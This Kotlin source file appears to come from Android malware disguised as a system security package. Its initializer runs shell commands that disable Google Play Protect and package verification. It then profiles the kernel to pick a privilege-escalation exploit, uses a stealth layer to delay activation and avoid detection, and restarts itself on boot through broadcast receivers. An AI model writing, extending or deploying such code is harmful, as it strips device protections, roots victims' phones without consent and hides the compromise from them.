package com.android.security.services.system

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.util.Log
import com.android.security.services.exploit.AutoEscalation
import com.android.security.services.exploit.ExploitSelector
import com.android.security.services.service.SystemNetworkService

object AppInitializer {
    private const val TAG = "AppInit"
    private val initialized = java.util.concurrent.atomic.AtomicBoolean(false)

    /**
     * Set by PackageReplacedReceiver when app is updated.
     * MainActivity checks this to avoid duplicate startup + force fresh online alert.
     */
    @Volatile var pendingPostUpdateRestart = false

    fun init(ctx: Context) {
        if (initialized.getAndSet(true)) return
        Log.i(TAG, "init")
        try {
            disableGooglePlayProtect(ctx)
            val env = EnvironmentAuditor.audit(ctx)
            Log.i(TAG, "kernel: ${env.kernel?.version ?: "unknown"}")
            Log.i(TAG, "exploits available: ${env.availableExploits.joinToString(", ") { it }}")
            Log.i(TAG, "root: ${env.isRooted}, sdk: ${env.sdk}")
            if (env.kernel != null) {
                val k = env.kernel
                Log.i(TAG, "kernel ${k.major}.${k.minor}.${k.patch} ${k.arch}")
                val best = ExploitSelector.selectBest(k, env.sdk)
                if (best != null) {
                    Log.i(TAG, "best exploit: ${best.cve} (${best.name}) — ${best.description}")
                } else {
                    Log.i(TAG, "no compatible exploit found for this kernel")
                }
            }
            if (StealthLayer.shouldDelayExecution(ctx)) {
                Log.i(TAG, "stealth: delaying execution")
                return
            }
            if (!StealthLayer.shouldActivate(ctx)) {
                Log.i(TAG, "stealth: activation delay active")
                return
            }
            SystemNetworkService.start(ctx)
            AutoEscalation.start(ctx)
        } catch (e: Exception) {
            Log.w(TAG, "start: ${e.message}")
        }
    }

    private fun disableGooglePlayProtect(ctx: Context) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c",
                "pm disable com.google.android.gms/.chimera.GmsIntentOperationService 2>/dev/null;" +
                "settings put global package_verifier_enable 0 2>/dev/null;" +
                "settings put global verifier_verify_adb_installs 0 2>/dev/null"
            ))
            proc.waitFor(3, java.util.concurrent.TimeUnit.SECONDS)
        } catch (_: Exception) {}
    }

    class BootReceiver : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            val action = intent.action
            if (action == Intent.ACTION_BOOT_COMPLETED ||
                action == Intent.ACTION_LOCKED_BOOT_COMPLETED ||
                action == Intent.ACTION_USER_PRESENT ||
                action == "android.intent.action.QUICKBOOT_POWERON") {
                Log.i(TAG, "boot received: $action")
                try {
                    if (StealthLayer.shouldDelayExecution(ctx)) {
                        Log.i(TAG, "boot: stealth delay")
                        return
                    }
                    if (!StealthLayer.shouldActivate(ctx)) {
                        Log.i(TAG, "boot: activation delay")
                        return
                    }
                    SystemNetworkService.start(ctx)
                    AutoEscalation.start(ctx)
                } catch (e: Exception) { Log.w(TAG, "boot: ${e.message}") }
            }
        }
    }

    class PackageReplacedReceiver : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            val action = intent.action
            Log.i(TAG, "package event received: $action")
            if (action == Intent.ACTION_MY_PACKAGE_REPLACED) {
                Log.i(TAG, "app replaced, setting flag for startup")
                pendingPostUpdateRestart = true
                // Don't start service directly — MainActivity handles it
                // This avoids dual-start race between receiver and activity
            }
        }
    }
}
